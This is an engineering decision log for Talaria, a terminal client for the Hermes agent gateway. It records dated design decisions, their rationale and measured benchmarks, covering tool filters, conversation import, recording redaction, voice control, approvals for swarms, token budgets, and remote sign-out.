1. The person's switches are kept apart from the filter, as names with on or off. Ctrl+S reads the filter of the server again and
   puts the switches into it. When it is not the filter that the marks showed, a question shows the new one first, and the yes
   counts for that filter only: the read is made once more after it, and another change asks again.
2. Only the names of switched tools are added or taken out ([`filter.rs`](../../crates/talaria-core/src/mcp/filter.rs)). Patterns and
   names that the server does not have stay word for word. A tool that a pattern decides cannot be switched. The kind of list
   stays. The filter goes away only when every tool is on and no such entry is left.
3. What a save cannot carry over is named in a question. That is the `exclude` list next to an `include` list, and an
   entry that is no plain text.
4. The list of servers shows an administrator's filter in place of the person's own, and a save replaces the own one. So the read
   before a save also takes the filter from the profile's file (`GET /api/config?include_defaults=false`), and the switches go
   into that one. The names of the administrator do not get into the file.
5. After the save the filter is read once more. "Saved" is said when it shows what was sent. Another filter there is
   said to be another filter, and the marks follow it. A save without an answer is read back too and never repeated.

**Rationale.** Hermes has no revision for this route and no way to change one name. Its answer repeats what was sent, also when an
administrator's setting for `tools` stays in force, so only the list of servers tells the truth. A pattern stands for tools that
the server may get later: writing it out as names would change what it means.

**Consequence.** Between the read and the save lies one round trip in which a change of somebody else is lost. A save is four requests.
A gateway that cannot show the file gets the filter of the list, as if nobody had pinned one.
The list of tools needs a test in each visit to `/mcp`, with `refresh`, because the number of tools that Hermes knows is what the filter left.

**Rejected.** Editing patterns: `config.yaml` is the place where their meaning can be seen. A key that saves over a change of somebody else
without showing it. Taking the answer of the route as the proof.

**Revisit when.** Hermes gives the route a revision, or a way to switch one tool.

### An old conversation goes on in a copy, and one yes makes one copy

**Decision.** "Continue in Hermes" imports a conversation of Claude Code or Codex, reads that import back, and writes the text into a
new session with `session.mutate` and the operation `import`
([`foreign_sessions.rs`](../../crates/talaria-app/src/foreign_sessions.rs),
[guide](../coming-from-other-agents.md#go-on-with-an-old-conversation)). The owner approved on 2026-12-28 that this copies the whole
conversation and that the size is shown first. Five rules hold it:

1. Nothing of another program is asked for before the person changes to that source, and nothing is imported before the yes.
2. The import is read with `session.history`, and every row is checked before it is copied: the count, the order of the speakers, the
   last turns against the preview, and the marks of a text that Hermes shows in another form. When a check fails, the raw text
   comes from `session.export` if it surely fits into one message. Otherwise nothing is copied.
3. The id of the copy is made from the id of the import, `<import>-c1`, then `-c2`. So any Talaria on any computer finds the copies of a
   conversation, without a file of its own. Hermes never gives out the id of a deleted session again. It answers `storage_unavailable`
   for one, the same as for a store that fails: then the same request goes once more, and after that the next id is tried. The title
   stays the one of the question.
4. The request is written once for each yes, with its request id, and sent unchanged until Hermes answers. After three lost
   answers the person decides, and Enter sends the same request again.
5. When the import, the size or the number of copies is not what the question said, nothing is copied and the question comes again.

**Rationale.** Hermes keeps an import read-only: every prompt in it is refused with `session_read_only`, and there is no call that
changes this. A copy is the only way that works with stock Hermes 1.1.1. An export adds about 1 KB to each message, so 8,000 short turns
do not fit into the 8 MiB that Talaria takes at once; the same history is about 1.3 MB. Hermes keeps a receipt for the pair of
session id and request id. The same pair gives the first answer again. The same session id with another request id is refused with
`revision_conflict`, and that refusal is the last guard when two windows copy at the same time.

**Consequence.** Hermes holds the text twice. The copy has the text as it was written, also what looks like a credential: it stays in the
person's own Hermes, and a text with holes would be a different conversation. A title can be used once, and the import has the
plain one, so the copy is called "… (continued)". The size in the first question is an estimate from the last 40 turns,
and the question says "or more" when one of them is longer than a preview holds. Hermes decides whether the old folder is there, because
it can run in a container. Its answer is only in the live list, and only while somebody has the import open, so Talaria opens
the import for a moment, without its messages. For an older import on this computer Talaria looks for the folder itself as well: it can
be gone since, and Hermes refuses every prompt in a session whose folder is gone.

**Rejected.** A question that asks for the size after an import, because then something was copied before the yes. A file of
Talaria that remembers the copies: it would know nothing about another computer. Sending the old conversation as a prompt: it costs a
turn at once. Offering an import above 10,000 turns or 5 MiB: Hermes refuses it.

**Revisit when.** Hermes can continue an import itself, tells the size of a conversation before the import, or updates an import whose
log has grown.

### Text of another program is in no recording

**Decision.** The request log withholds the answers of the three `session.foreign` calls, of `session.history` and of
`session.export`, the payload of an import, and the words of listed imports ([format](../formats/frame-log.md#redaction)). While a page of another program is in front, and
while its last turns wait unsent in the prompt box, the screen is not recorded.

**Rationale.** A flight recording is on by default and holds what a person does in Hermes. What another program wrote before was never
said to Hermes, and a look at a list is no reason to keep it. `session.history` and `session.export` are withheld for every
session, because a recorder cannot know from an id which session is an import. A copy reads the export when the history shows a
text in another form. The other reader of an export, the export dialog, writes the text to the file that the person named.

**Consequence.** The history of a new session is recorded once it is open, like that of any session.

### A council leaves one receipt, at the end of its turn

**Decision.** When Hermes asks advisor models first, their count stands on the working row, their first lines in a live block above it,
and one receipt row is written when the turn has ended, after the reply and before the turn receipt
([`council.rs`](../../crates/talaria-core/src/session/council.rs), [guide](../terminal-ui.md#a-turn-that-asks-advisor-models-first)).
Five rules keep the row true:

1. The working row says "finished" and the receipt "answered". Hermes counts a failed advisor as finished, so the two are different numbers.
2. An advisor is its place in the round. Two advisors can have the same name and the same words.
3. "Written by" needs a turn that completed with an answer. Hermes names the aggregator after an interrupt too, and it calls a turn
   completed when the aggregator sent nothing; `failure_reason` tells the two apart.
4. After a fallback the row says "another model", because no frame of the four names the new one.
5. When a whole round may be missing, the row starts with "council (seen in part)".

**Rationale.** A row in the scrollback cannot be changed ([ADR-0009](../../platform-specs/04-architecture/adrs/0009-finished-output-lives-in-native-scrollback.md)),
and who wrote, how many rounds there were and whether there was an answer are known only at the end. The texts are not a cell while the turn
runs, so they hold no finished output back. The texts of a finished turn are not carried into a session that Talaria reads again from Hermes:
Hermes does not store them, and the place of the row in the stored conversation would be a guess.

**Consequence.** The row is missing when the end of the turn was not seen: in the background, or while the connection was down.

**Rejected.** A receipt per round, or one when the aggregator starts: both say who writes before anybody has. A timer or a count of our own.
Comparing names. Storing the texts on disk.

**Revisit when.** Hermes numbers the rounds, names the model that wrote, or stores what the advisors said.

### Only the list read afterwards says that something was removed or updated

**Decision.** `/capabilities` says "Removed" when the list that is read after the removal no longer has the skill or plugin, and "Updated"
when the next look shows it: a plugin at another commit, a skill that Hermes no longer reports. Exit codes and answers only choose the
sentence for the other cases. When an answer is lost, Talaria says that it is not known, sends nothing again and reads.

The questions promise only what Hermes v1.1.1 does:

- *Rights.* Hermes asks about more rights for plugins of its catalog that are not official. For every other plugin the first question
  says that Hermes takes the new version as it is. The yes is not bound to what was shown, so Talaria reads the manifest before
  and after the update and names what is more than the person saw. A manifest that it cannot read or does not understand
  gives a sentence too.
- *Scan.* Only a plugin from an address with the verdict "caution" gets a second question, and only that yes sends `force`. For a
  skill the question says that Hermes does not ask.
- *Changes of the person.* A skill that was changed is left alone: Talaria never sends `--force`. For a plugin the question says that
  changed files are replaced.
- *Hub skills.* "No update reported", never "up to date".

One skill is updated with `cli.exec`, because the route of the dashboard updates all of them.

**Rationale.** Removals and skill updates run in the background. `hermes skills uninstall` can end with 0 while a skill of that name is
still listed, and `hermes skills update` ends with 0 when it skipped a skill that the person had changed. Both were measured with the
stock program. A sentence such as "checked" or "safe" would claim a review that nobody made.

**Consequence.** After a removal no running session loads its skills again; new sessions no longer have it. A look costs time: Hermes
contacts every source. So it happens only with a key, and once more after an update.

**Rejected.** The table of `hermes skills check`, which is made for people. "Update all" as the only offer. Free text for the source of
a search: Hermes treats an unknown one like its official source without a word.

**Revisit when.** Hermes answers with what it changed, binds the yes to a commit, or
[asks for skills too](QUEUED.md#i-099-what-hermes-does-not-say-about-an-update).

### The recording goes first, and one stop follows a reconnect

**Decision.** While the microphone is open, `Esc` ends the recording and nothing else, in the chat, in every view and over a question of
Hermes. The rest of the same key press belongs to nobody. The record key works everywhere too. This is decided at the top of
[`terminal_input_actions`](../../crates/talaria-cli/src/run.rs), before any view sees the key, and every full-screen view is drawn
one row shorter so that one shared row can show the recording. Another program does not get the terminal: the editor is refused
with the key that ends the recording, and Ctrl+Z ends it first.

After a lost connection Talaria sends `voice.record stop` once, at once, when all of this is true: it asked for a recording,
nobody confirmed its end, and the session is still open here, also because leaving it failed. That covers a start whose answer was lost, and a recording that was being
written down. It never sends a start. Words that come then go into the draft, also with `voice.submit_mode: direct`.

`voice.tts {"stop": true}` goes out only after this Talaria asked this gateway to speak.

**Rationale.** A microphone nobody sees is worse than a view that needs a second `Esc`. A rule in each view would be
forgotten in the next one: 26 of 30 views had no sign of a recording. Hermes knows a session, not a client, so a stop also ends what
another client records there; sent at once it can only meet the recording this Talaria left behind. For a recording that is being
written down the second stop brings the words to the new connection. Sending them by themselves would surprise
somebody who has done other things since. Speech has no owner in Hermes: a stop ends all of it on the gateway, so Talaria does
not send one for speech it never asked for.

**Consequence.** Hermes cannot throw a recording away, so after `Esc` its words still arrive; they go into the draft. Hermes confirms
the end of speech only when the player has ended, up to 20 seconds later. After one second Talaria says that it has asked.

**Rejected.** A line in each view. Closing the view and ending the recording with one press. Repeating a stop that failed: the person reads
"Recording state unknown" and decides.

**Revisit when.** Hermes ends a recording with its connection, can discard one, or names the owner of speech.

### No text goes out when nobody could hear it

**Decision.** Client voice looks for the player before a text leaves for the speech service, asks for the second sentence only while
the first is playing, and after a failed player sends nothing until the setting changes or `/voice read on` is typed. After `stop`, a
recorder has 1.5 seconds to end, and 5 when it has already sent sound; then it is killed and the sound that arrived is used
([`transport.rs`](../../crates/talaria-app/src/voice/transport.rs)).

**Rationale.** A speech service costs money and sees the text. The old 450 ms for a recorder were measured with programs
that close at once. How long a real sound card takes is not known, and the words were lost when it took longer.

**Consequence.** With a slow sound card a person sees "transcribing…" for up to five seconds longer. A sound card that never closes
costs nothing but that wait.

**Revisit when.** Somebody measures the recorders of the guide with real microphones.

### A yes for the session starts plans and swarms from Talaria itself

**Decision.** A person can say yes to Hyper plans and `/swarm` charters once for a session
([guide](../workflows/session-yes.md)). This replaces decision 6 of #272, "There is no session-wide waiver", for these two.
For the lead nothing changes: it asks before every run, and it is never told that a yes stands. Six things hold it:

1. The yes is in the memory of one window ([`session_yes.rs`](../../crates/talaria-core/src/session_yes.rs)). The type cannot
   be written to a file, and only keys of that window give it.
2. Talaria starts the run of a covered plan itself, as it always did for a charter. The lead gets the path, the revision, the
   run and the limit afterwards. So the limit is an argument that Talaria gives and not one that the lead can leave out, and no
   approval can get lost on its way. A run that the lead starts has no mark of the yes, whatever its limit is.
3. A plan counts as the person's own only when Hermes names the submission of this window for the turn, and says at the end
   of the turn that exactly one prompt was in it ([`author.rs`](../../crates/talaria-core/src/session/author.rs)). No other turn
   may have come after it, also none that this window missed: a plan that got ready behind another session is read on the way
   back, and by then a scheduled job can have written to its file.
4. A plan has no token limit of its own, so the yes comes with one. Talaria proposes the highest of 500,000, 100,000 for each
   agent and ten times the estimate, and never more than `budget.tokens` of `staffing.toml`.
5. Before Talaria starts a plan it looks for any run of the same work
   ([`plan_starts.rs`](../../crates/talaria-workflow/src/runner/plan_starts.rs)), because the lead sometimes types the start
   command in the turn in which it wrote the plan. A start by command holds a shared lock on the folder of the runs until its
   own folder is there, and Talaria takes that lock alone before it looks. The other way round, a start by command is refused
   while the run under the yes works.
6. Whatever is not plainly covered asks as before, and one line says why.

**What the yes never covers.** A check command that the person has not approved in this session, in this folder. A plan from a
file. A turn that nobody prompted in this window, so also a follow-up run. A prompt that was joined with others or got another
message. A plan over the limit. A plan or charter that has a run already, whoever started it. Scripts and built-in workflows, a
remote gateway, higher limits, another model for a piece, resume and restart, joining and landing, removing folders, posts to GitHub, parked
questions and `/second-opinion`.

**Rationale.** A standing yes in the context of the model would outlive its end, a compaction and a copy of the session, and
scheduled jobs would read it in the skill. With the lead between the yes and the run there would also be a gap: a yes that is
taken back could still start something, and nobody could tell whether the run is the approved one. Talaria closes both by starting
the run.

**Consequence.** The lead did not start the run, so it has no notice of its end. `talaria workflow result --wait <run>` waits
for it and starts nothing. A plan that was finished while another session was in front is kept now and opens on return, also
without a yes; before, it was dropped. A plan that the lead writes over the approved one, in a turn that nobody asked for, is
named in one line and opens only on `/hyper plan`, so nothing comes up over what a person types. When Hermes does not take the message about a start, its text does not go to the
composer, where one Enter would send it as a prompt of the person. An approval of one plan by hand still goes through the lead, and
comes back to the composer when it gets lost, as before.

**Rejected.** To tell the lead that it need not ask: see above. A setting or an option that gives the yes: then a session that
nobody watches could start runs. To ask Hermes's transcript who wrote a prompt: another window can send the same words.

**Revisit when.** Hermes sends an event when a running turn gets another message, a plan gets a field for its limit, or the
runner can prove who approved a script.

### A swarm stops its workers when only the share for the final answer is left

**Decision.** Workers go on until only the held-back share of the tokens is left. A turn that still works then is stopped, a
planning turn of the coordinator too, and the final turn gets the rest
([`running_out.rs`](../../crates/talaria-workflow/src/swarm/state/running_out.rs)). The owner approved that a swarm may stop a
running agent for this. It replaces the rejection of "a share that no running worker can touch" of 2026-12-25, which let one worker
take the last 89,000 of 500,000 tokens of a real run, so that nobody said what was left to do.

**What is promised, and what is not.** No request begins after the limit, and no worker's request begins once only the share is
left. "Never more than approved" would be false: Hermes reports the tokens of a request only when the next one begins, so one
request of each agent can be under way when a limit is reached. It names none for a request that was cut off, so the numbers of the
run leave that one out. If the requests under way take the share too, there is no final answer, and the end of the run says so. The
limit is never raised for an answer.

**It is a line of its own in the journal.** The live number of tokens is not recorded, so a resume could not come to the same
decision by itself. `swarm_share` holds what the budget read and which turns end, and it is written before anybody is stopped. The
stop then goes the way of a [piece that the person stopped](../workflows/swarms.md#stop-one-piece), with a source of its own, so
nobody is told that a person did it. The number stays the least that the swarm takes for used: what was only streamed can be
missing from the record of a turn that was stopped.

**A stopped piece waits again.** It has no result, no failure and no closed route, and goes on in its folder. A verifier is not
stopped, because the answer that it judges is there already.

**After a kill.** Hermes goes on with a turn while nobody watches it. A resume asks `session.stats` for the tokens of each such
session before it decides anything, and
[stops the ones that went too far](LEARNINGS.md#2026-12-28--an-agent-that-is-refused-at-a-resume-goes-on-in-hermes). When the final
turn is on record and was never sent, and the resume has a larger budget, `swarm_let_go` ends it without an answer: the person
paid for work, not for an answer to a budget that no longer counts.

**Money is left out.** Hermes names the cost of a turn only when it has ended (measured: $1.45 of an approved $1.00). A price
that Talaria guesses could stop work that is within the limit. The guide advises a token limit beside the money.

**Rejected.** To ask the worker for a summary before the edge: that is one more request of unknown size, and it would have to
begin before the edge, while there is still room for work. A larger share: it would only move the edge.

**Revisit when.** Hermes reports tokens or cost while a request runs.

### A skill inside a prompt is loaded by the first word of a second request

**Decision.** A name that a person chose with Tab in the middle of a prompt is loaded in two steps. Talaria sends
`slash.exec` with the names in front of the whole prompt (`humanizer rewrite this with /humanizer`) and gets the message that Hermes
builds for a skill. It puts the person's own words back into that message, and sends it with `prompt.submit`, `session.steer` or an edit
of the queued prompt ([`skill_message.rs`](../../crates/talaria-core/src/commands/skill_message.rs),
[`prompt_skills.rs`](../../crates/talaria-app/src/app/prompt_skills.rs)). "Skill loaded: /humanizer" appears when the turn with that
message has started. A name that nobody chose is plain text.

**Rationale.** Stock Hermes v1.1.1 looks for a skill only in the first word of a prompt. A name in the middle reaches the model
as plain text, and a completion alone would promise a skill that is not there. `prompt.submit` with the name in front loads
it too, but Hermes writes a dash as two hyphens there, and the words of the person must arrive as they are.
Loading every name that is typed would turn a path or a remark about a skill into a request.

**Consequence.** Such a prompt needs one more answer from Hermes before it leaves, so later prompts wait for it. When Hermes
refuses, the prompt comes back into the composer and nothing was sent; sent again it is plain text. Talaria reads the form of
Hermes's message to show only the typed words in the conversation, the queue and `/rewind`. If a later Hermes changes that
form, the prompt is not sent and Talaria says so.
The list opens from the names that are in memory, so no key in a prompt asks Hermes anything. Hermes loads at most five skills at once.

**Rejected.** Sending the names in front of the prompt as a command: the conversation would show words that nobody typed, and
Hermes would drop a word that starts with `/` at the front of the prompt. Reading the file of the skill in Talaria: on a remote
gateway it is not here, and Hermes also fills in the settings of a skill.

**Revisit when.** Hermes loads skills that a prompt names anywhere, or gives a prompt a field for them.

### The slash list finds the settings of Hermes, and says so

**Decision.** A search in the slash list also shows the settings of `/config` that match, by key and description, below all commands
and under their own heading. Each row has the tag "Hermes setting" and the whole key. The first row stays the
command that it was, so Enter on `/theme` still runs it; a setting opens only after a person went down to it.
The settings are read once, when somebody first types two letters, and kept until the profile or the host changes
([`settings_search.rs`](../../crates/talaria-app/src/app/settings_search.rs)).

**Rationale.** `/config` shows the settings of Hermes, not Talaria's. "theme" finds the look of Hermes's own command line and
of its web dashboard, and "bell" its own bells. Without the tag a person would change those and wait for
Talaria to look different. Talaria's `/theme` is what most people want, so it comes first.

**Consequence.** `/config` opens on the row without a filter, so one Esc leads back to the conversation. Settings that `/config` cannot
show are not in the list, because both read the same schema. When they cannot be read, one line under
the commands says that they are missing, and the next time the list opens Talaria asks again.

**Revisit when.** Talaria gets a screen for its own settings. They then belong in the same list, with their own tag.

### A flight recording holds whole screens, and a player interprets them

**Decision.** The recorder composes the finished rows above the input area and the live rows into one screen
([`recording.rs`](../../crates/talaria-tui/src/terminal/recording.rs)) and writes what changed, with a whole screen after at
most 64 changes. `talaria flight replay` rebuilds the screens with a small interpreter of its own
([`recorded.rs`](../../crates/talaria-tui/src/terminal/recorded.rs)) and draws them as cells in the alternate screen. No byte of a
recording goes to the terminal.

**Rationale.** A recording was never what the person saw: each redraw cleared the finished rows above the input area. A player that passes the
recording on to the terminal would let a tool's output, or a file somebody sent, change the title, the clipboard or the modes
of the terminal. It could not cut a screen that is wider than the window either.

**Consequence.** Older recordings are recognised by the records that hold finished rows alone, and the player puts those
rows back above the live ones. Where the live rows began is not in them. The player takes the first row that was drawn,
and one row more above the message box and the logo. Playback has no colours, because the recorder never kept them. When
a window grows or gets narrower, terminals differ in which finished rows they pull back or wrap anew, and Talaria does
not know. The recording follows the assumption of the program, so finished rows can stand higher or lower there than
they did.

**Rejected.** Recording the bytes that go to the terminal: a draft and a secret would be in them, in pieces that nobody can
find. A complete terminal emulator in the program: it would be there for the few sequences that Talaria writes.

**Revisit when.** Recordings keep colours, or people want to play recordings of other programs that use more sequences.

### A clip shows all it contains before it is written

**Decision.** `talaria flight clip` writes an asciicast v2 that begins with the whole screen of its first moment. The preview is
made by playing the bytes that will be written, and lists every distinct line and every note, never shortened
([`clip.rs`](../../crates/talaria-tui/src/replay/clip.rs)). It asks for `yes`. It uploads nothing and offers no link.

**Rationale.** Only credentials are removed from a recording. What else must not leave the computer, only the person can say,
and only of lines that were shown. A preview from another source than the file could miss some.

**Consequence.** The preview of a long clip is long. Version 2 instead of 3, because more players read it.

**Revisit when.** Players in common use read version 3.

### The Inbox: a run is read when it is open, no timer, and a question before the first reply

**Decision.** Four things about [finished runs in `/cron`](../terminal-ui.md#finished-runs-in-the-inbox) (#888), the third
in the owner's words.

1. *What counts as read.* `inbox.read` goes out after the session of the run is in front, never when Enter is pressed. A run that
   could not be opened stays unread. A mark on its way is an overlay over the list: an answer to a list that was asked for before
   Hermes took the mark cannot undo it, and every later list wins, because another client may have changed it.
2. *No timer.* `inbox.list` goes out when `/cron` opens, after a reconnect, on the reload key and on `cron.changed` or
   `sessions.changed` while it is open. Events in a row become one request, and only one is under way at a time
   ([`inbox.rs`](../../crates/talaria-core/src/cron/inbox.rs)).
3. *The first reply.* On a gateway reached through a sign-in, Talaria asks "This turns the scheduled run into a chat. Send?" and
   keeps the message until the answer. The check sits in `reduce` in [`app.rs`](../../crates/talaria-app/src/app.rs), which every
   prompt passes, so `/queue`, "send now", a pasted text and a skill cannot get round it. Enter does not answer, because
   it has just sent the message.
4. *What is said about replies* follows `info.source` of the session, not the place it was opened from. `cron` is a run that nobody
   continued. After a continuation Hermes says `gui`, and then it is an ordinary chat on a local gateway too.

**Rationale.** Hermes converts a run for the clients it calls `gui`, which are Hermes Desktop and everybody who signed in. A local
terminal gets a refusal. The conversion cannot be undone and shows for every client, and nothing in Hermes announces it beforehand.

**Consequence.** For a run that is not in the Inbox, Talaria asks as well, and Hermes then refuses the message. Before the list was
loaded, Talaria cannot know which of the two it is, and says so. `talaria -p --resume` has nobody to ask and sends.

**Rejected.** To mark as read on Enter: a failed open would hide a result that nobody saw. To ask before each message: after the
first one there is nothing left to protect.

**Revisit when.** Hermes converts for a local terminal too, or says in the snapshot whether a reply would convert.

### A sign-out asks the gateway first, and never keeps the tokens because of its answer

**Decision.** Signing out of a remote gateway, removing it, changing its address and signing in again end the login on
the gateway that gave it out ([`sign_out.rs`](../../crates/talaria-app/src/remote_store/sign_out.rs)). The gateway is
asked under the lock that a renewal of the same tokens takes, for at most five seconds, and then the tokens are deleted,
whatever it said. `remotes.lock`, for which every other change of a remote waits, is never held meanwhile; what was read
under it is checked again afterwards. A sign-out or removal keeps the record of the sign-in until the tokens are gone. A
new address or sign-in is saved first, with the old one as `pending_retirement`, and then the old one is ended.

**Rationale.** Asking needs the tokens, so they cannot go first. A sign-out that is killed while it waits leaves a whole
sign-in, and the same command works again. A replaced login must not block the new one, and its record makes the next
change try again. Tokens are sent to the address in the `gateway` file beside them and never to the one in
`remotes.toml`, which may have changed.

**Consequence.** `POST /auth/native/logout` exists for the web app of a gateway only; `hermes serve` and `hermes
dashboard` answer it with `revoked: false`, and so does the web app for a login that is already over or that got no id.
So after such an answer Talaria sends the request of a dashboard page's own sign-out, `POST /auth/logout`, with the tokens
as its cookies, whose answer says nothing, and then looks: the login has ended if the gateway refuses an access token
that has time left, or else the refresh token. Everything else is "not confirmed". A web app puts its own name behind
its cookies, which a client cannot know, so the second way never ends a login there. One case looks better than it is: a
web app that ended the login but could not write that down accepts it again if it restarts before its next write.

**Rejected.** Deleting first and asking from a copy in memory: a kill in between leaves a login open that nobody can end.
Asking under `remotes.lock`: a silent gateway would stop every other window for seconds. Renewing tokens without a login
id first, to learn the id: it makes a login live longer that should end, and one from before the ids never gets one.
Writing version 2 of the token file for the id: an older Talaria would call the person signed out, while it skips a key
that it does not know.

**Revisit when.** Hermes ends logins in the same way on all of its servers, or tells the client why it did not end one.

### An edit of a scheduled job looks at the job again and sends only what the person changed

**Decision.** A save in the form reads the job once more, compares it with what the person last saw, and only then sends
the changed fields to `PUT /api/cron/jobs/{id}` ([`cron.rs`](../../crates/talaria-app/src/cron.rs), `edit`). What is compared
is one fingerprint for each part that a person can change, also of parts that the form does not show
([`record.rs`](../../crates/talaria-app/src/cron/record.rs)). When one differs, nothing is sent and the person decides. When
the job has the wanted values already, nothing is sent either, which makes a second save after a lost reply safe.

**Rationale.** Hermes has no version check for a job: the last writer wins. It works out a new next run whenever the
schedule is in the request, also when it is the same one, so an unchanged field must stay out of it. A run changes the
job too (last run, next run, runs done), so the whole record cannot be compared, or every run would look like an edit by
somebody else.

**Consequence.** Between the second look and the write, a change of somebody else can still be overwritten. That takes
milliseconds now, and not the minutes for which a form is open. A setting that a later Hermes adds is kept, but a change
of it elsewhere goes unnoticed until it is on the list `OTHER_PARTS` in
[`edit.rs`](../../crates/talaria-core/src/cron/edit.rs).

**A value that looks like a credential** never reaches the form. Its field is locked and says why, so the text that is
shown in its place cannot be saved. For the same reason such a delivery target is no longer on offer.

**Rejected.** Remove the job and create it again: that loses the id, the run history and all settings that the form does
not show, and stops a run that is under way. Asking the gateway first whether it accepts the write: the only way is a
write.

**Revisit when.** Hermes takes a version or an `If-Match` for a job, or the socket call `cron.manage` gets an edit.

### Voice: one statement, only settings that work, and no 100 ms check

**Decision.** Three things, the first and the last with the owner's yes.

1. [Privacy and data](../privacy.md#voice-when-talaria-listens-and-where-the-sound-goes) says in one place when Talaria
   listens, where the sound goes and what a spoken word can do. A change of the voice code that makes a sentence there wrong
   changes the sentence too.
2. [The guide](../configuration.md#client-voice) lists only voice settings that work. The 13 planned ones are dropped:
   `transport` and `speech_scope` in `[voice]`, and all of `[voice.audio]` and `[voice.hermes]`.
3. "Speech stops within 100 ms" is no longer a release check. The guide says what happens: Talaria ends the player and starts
   no recording until it is gone, and the sound card can play a little longer. The program still waits at most 100 ms for the
   player to end, and does not record if it has not.

**Rationale.** The facts about voice were spread over three guides and this file. Device, rate, channels and format are arguments
of the two helper commands, `read_aloud = false` with `[notifications] speech` gives alerts without replies, and the relay is
always the attached gateway with the selected profile. No measurement of the 100 ms was found, and the releases since v0.8.0
went out without one: only a cable or a second microphone can measure what a loudspeaker plays.

**Rejected.** Building the 13 settings: they would be a second way to say what the commands say. Keeping the number as a goal in
the guide: nobody can check it there.

**Revisit when.** Somebody hears speech run on after a stop. [The study of a hands-free helper](../explorations/full-duplex-voice.md)
has a way to measure it.

### One yes can hold for a session, and `!` commands stay with Hermes

**Decision.** The owner answered the questions that waited in QUEUED.md; [ARCHIVE.md](ARCHIVE.md#answers-of-the-owner-of-2026-12-28) has
each answer. Two of them set a direction. A person may say once that workflows and swarms start without a question for the rest of the
session. `!` commands stay with Hermes, with its limit of 30 seconds. Two more belong to work on GitHub: going on with a conversation of
Claude Code or Codex copies all of it into Hermes, after the size was shown (#862), and a reply that would turn the stored result of a
scheduled job on a remote gateway into an ordinary chat asks first (#888).

**Rationale.** The yes for a session takes away a question that a person answers the same way each time, and leaves the limits of
each run. A `!` command that Talaria ran itself would skip a refusal of dangerous commands, and nobody would miss it until it mattered.

**Consequence.** Decision 6 of #272, "There is no session-wide waiver", ended with
[the change that built this](#a-yes-for-the-session-starts-plans-and-swarms-from-talaria-itself).

**Rejected.** A setting that gives the yes beforehand: then a session that nobody watches could start runs.

**Revisit when.** Hermes runs a command without its limit, or with a question instead of a refusal.

## 2026-12-27

### A recipe for another vendor's agent says who checked it

**Decision.** Every recipe in [`external-agents.md`](../external-agents.md) stands under one of two sentences: from the
vendor's documentation and not checked by Talaria, with the page and the date, or checked with
`talaria acp agents --probe`, with the date and the version. `external_agent_recipes_parse` in
[`docs.rs`](../../crates/talaria-cli/tests/docs.rs) refuses a recipe without one, and one that gives the agent Talaria's
files or terminal. An install command is there only when the vendor's page has it.

**Rationale.** The page was written from the vendors' pages, without starting one of the programs, and these change often.
A recipe that looks tested and is not costs a person more than one that says so.

**Consequence.** Each recipe also says what the agent does without a question. Four of the six change files without one
by default, and `allow_fs = false` does not prevent it, because these agents bring their own tools.

**Revisit when.** Somebody runs the probe against the real programs. Then the sentence above a recipe changes, not the test.

**Amended 2026-12-28.** The probe ran against the six real programs on Linux, without an account, and all six answered. Their
recipes now stand under the second sentence. It covers only that the program starts and gives its name, so the page still
says that signing in, sessions and prompts are from the vendors' pages.

### The queue is sorted by what each entry waits for

**Decision.** [QUEUED.md](QUEUED.md) has four parts: can be built now, waits for the owner, waits for Hermes, deliberately not built. An
entry that waits for Hermes names the field, method or route to look for. One that waits for the owner has the question and a
recommended answer. What leaves goes to [ARCHIVE.md](ARCHIVE.md) with its reason.

**Rationale.** 58 of the 81 entries said only "no release owns it" or "it needs a Hermes change that has not shipped". Of the ten that
were called blocked, one still is as a whole. Two readers tried to disprove the first result and changed 13 of its 104 verdicts, so
each entry names what a reader can check.

**Rejected.** Priorities P1 to P3: they were given at different times and nobody used them to choose.

**Revisit when.** A part grows so long that nobody reads it to the end.

### Ten agents at once by default, and at most 20 in a swarm

**Decision.** `DEFAULT_MAX_IN_FLIGHT` in [`table.rs`](../../crates/talaria-workflow/src/staffing/table.rs) is 10 instead
of 5, and `budget.at_once` of a swarm goes to 20 instead of 16. A new swarm still starts with 4. The operator said yes to
both numbers.

**Rationale.** Measured with a stock Hermes (ae5e62d0fa) and a local stand-in for the model that writes 20 pieces of text
a second, on 4 cores that everything shared. Hermes is one process and can use about one core. Middle of three runs,
while all agents work:

| | 5 agents | 10 agents | 20 agents | 30 agents |
| --- | --- | --- | --- | --- |
| Cores that Hermes uses | 0.27 | 0.45 | 0.82 | 1.09 |
| First word of a prompt in another window, middle | 0.1 s | 0.1 s | 0.3 s | 2.1 s |
| The same, longest wait | 0.1 s | 0.3 s | 2.0 s | 10.7 s |
| The whole run, a turn takes about a minute | 62 s | 63 s | 71 s | 82 s |

Ten agents finish twice the work of five in the same time and other windows do not feel it. At 20 the core is nearly full.

**Consequence.** A provider without a number of its own gets the ten too. One that allows fewer requests at a time
answers with a limit, and the scheduler waits; [`staffing.md`](../workflows/staffing.md) says to set a number for it.

**Rejected.** 30 in a swarm: the core is full for the whole run, and a prompt in another window waits for seconds. More
than 4 for a new swarm: a swarm that starts small costs less while its coordinator finds out what the work is.

**Revisit when.** Hermes runs its agents in more than one process, or models write much faster: ten agents with 60 pieces
a second use as much as 20 with 20.

### A piece that the person moves changes its step with its next turn

**Decision.** The turn that runs goes on. The rules keep the wanted step beside the one that the turn is on
([`moving.rs`](../../crates/talaria-workflow/src/swarm/state/moving.rs)) and take it when the piece needs another turn, also
after a limit for which the old step had one more model. The failed checks of the old step do not count on the new one.

**Rationale.** What a turn has done is paid for. Whoever wants it to end now can stop the piece.

**Consequence.** The screen cannot always know the step of a piece that waits, because no line says it before a turn
starts. So the runner makes the question, from the rules.

**Revisit when.** People stop a piece only to have it started again on another step.

### At most three agents start at the same time

**Decision.** The scheduler lets a new agent in only while fewer than three others are starting
([`scheduler.rs`](../../crates/talaria-workflow/src/schedule/scheduler.rs)). A start ends with the first `agent.step`
of the session, which Hermes sends just before it asks the model, or with anything that comes later in a turn, or after
ten seconds. A session that goes on does not count. There is no setting for it.

**Rationale.** Measured with a stock Hermes (ae5e62d0fa) and a local stand-in for the model, whose turn takes about a
minute. Middle of 2 or 3 runs, before and after:

| | 10 agents | 20 agents | 30 agents |
| --- | --- | --- | --- |
| First answer, middle agent | 3.3 s, 2.2 s | 4.6 s, 3.2 s | 5.3 s, 4.0 s |
| First answer, last agent | 3.4 s, 2.8 s | 6.6 s, 6.1 s | 9.7 s, 13.2 s |
| Longest wait for a receipt of a prompt | 1.0 s, 0.1 s | 3.3 s, 0.2 s | 5.9 s, 1.0 s |
